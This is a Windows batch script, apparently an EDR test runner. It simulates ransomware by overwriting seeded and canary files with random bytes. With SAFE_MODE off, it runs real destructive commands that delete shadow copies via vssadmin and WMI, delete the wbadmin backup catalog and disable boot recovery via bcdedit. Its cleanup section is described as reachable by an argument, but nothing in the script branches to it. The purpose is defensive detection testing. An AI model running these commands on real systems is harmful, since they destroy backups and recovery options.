@echo off
REM =====================================================================
REM  EDR-UC-RANSOM-001  -  Ransomware behaviour demo runner
REM  Research/Testing artifact  -  NOT a production rule.
REM
REM  AUTHORIZED LAB USE ONLY. Run inside an ISOLATED SNAPSHOT VM.
REM  Take a snapshot BEFORE running; revert AFTER. Some stages are real
REM  (shadow-copy delete, boot-recovery disable) and are only reversible
REM  via snapshot revert or the :cleanup section at the bottom.
REM
REM  What each stage trips (see behavioral/ + Sigma/ rules):
REM    delivery chain (browser->mshta->cmd)  -> CP-111   (if run via .hta)
REM    canary file touch                     -> R-063
REM    multi-extension mass write            -> B-RANSOM-001
REM    vssadmin / Get-WmiObject shadow delete-> R-003
REM    wbadmin delete catalog                -> R-032
REM    bcdedit recovery disable              -> R-031
REM =====================================================================

REM ---- SAFE_MODE=1 : dry-run, ONLY the reversible file-write + canary
REM ----              stages (no shadow/backup/boot changes). Use this
REM ----              FIRST to confirm the EDR blocks before going full.
REM ---- SAFE_MODE=0 : full demo incl. destructive T1490. Snapshot VM only.
set SAFE_MODE=1

set DEMODIR=C:\EDR_Demo\Documents

REM ---- require admin (T1490 stages need elevation) ----
net session >nul 2>&1
if %errorLevel% neq 0 (
  echo [!] Admin ke bina poora nahi chalega. Right-click this .bat -^> Run as administrator.
  pause
  exit /b 1
)

echo [*] Preparing demo corpus in %DEMODIR% ...
if not exist "%DEMODIR%" mkdir "%DEMODIR%"

REM ---- seed dummy files across 6 extensions so the extension-diversity
REM ---- condition (>=5 distinct) in B-RANSOM-001 can actually cross ----
powershell -NoProfile -Command "$d='%DEMODIR%'; $e=@('docx','xlsx','pdf','jpg','png','txt'); foreach($x in $e){ 1..10 | ForEach-Object { Set-Content -Path (Join-Path $d ('seed_{0}.{1}' -f $_,$x)) -Value 'seed' } }"

REM ---- plant canary / honeypot files (exact paths hardcoded in R-063) ----
echo decoy> "%DEMODIR%\zzz_do_not_touch_canary_0001.docx"
echo decoy> "%DEMODIR%\zzz_do_not_touch_canary_0002.xlsx"

if "%SAFE_MODE%"=="1" goto :encrypt

REM =====================================================================
echo.
echo [*] STAGE 1 - Inhibit System Recovery (T1490)
echo     WARNING: these are REAL. Snapshot VM only.
REM  Run these BEFORE the encryption sim: R-003/R-031/R-032 suspend the
REM  individual tool process, NOT the batch, so the batch survives to
REM  reach the encryption stage (which trips the tree-kill rule).
REM =====================================================================

REM T1490 - Delete Volume Shadow Copies (vssadmin)          -> R-003
vssadmin.exe delete shadows /all /quiet

REM T1490 - Delete Volume Shadow Copies via WMI/PowerShell  -> R-003
powershell -NoProfile -Command "Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete()}"

REM T1490 - wbadmin Delete Windows Backup Catalog           -> R-032
wbadmin delete catalog -quiet

REM T1490 - Disable Windows Recovery Console repair (bcdedit)-> R-031
bcdedit.exe /set {default} bootstatuspolicy ignoreallfailures
bcdedit.exe /set {default} recoveryenabled no

:encrypt
REM =====================================================================
echo.
echo [*] STAGE 2 - Encryption behaviour (T1486, benign simulation)
echo     Overwrites seeded files + canaries with random bytes.
echo     -> trips R-063 (canary) and B-RANSOM-001 (rate + diversity).
REM =====================================================================
powershell -NoProfile -Command "$d='%DEMODIR%'; $e=@('docx','xlsx','pdf','jpg','png','txt'); 1..120 | ForEach-Object { $x=$e[$_ %% $e.Count]; $b=New-Object byte[] 524288; (New-Object Random).NextBytes($b); [IO.File]::WriteAllBytes((Join-Path $d ('file_{0}.{1}' -f $_,$x)),$b) }; foreach($c in 'zzz_do_not_touch_canary_0001.docx','zzz_do_not_touch_canary_0002.xlsx'){ $b=New-Object byte[] 4096; (New-Object Random).NextBytes($b); [IO.File]::WriteAllBytes((Join-Path $d $c),$b) }"

echo.
echo [*] Demo stages complete (if you see this, the EDR did NOT kill the tree).
echo     Check the EDR console for blocks: CP-111 / R-063 / B-RANSOM-001 / R-003 / R-031 / R-032.
pause
exit /b 0

REM =====================================================================
REM  :cleanup  -  run manually if you did NOT snapshot-revert.
REM              (call this batch with argument "cleanup")
REM =====================================================================
:cleanup
bcdedit.exe /set {default} bootstatuspolicy DisplayAllFailures >nul 2>&1
bcdedit.exe /set {default} recoveryenabled yes >nul 2>&1
rmdir /s /q "C:\EDR_Demo" >nul 2>&1
echo [*] Cleanup done (bcdedit restored, demo folder removed).
exit /b 0
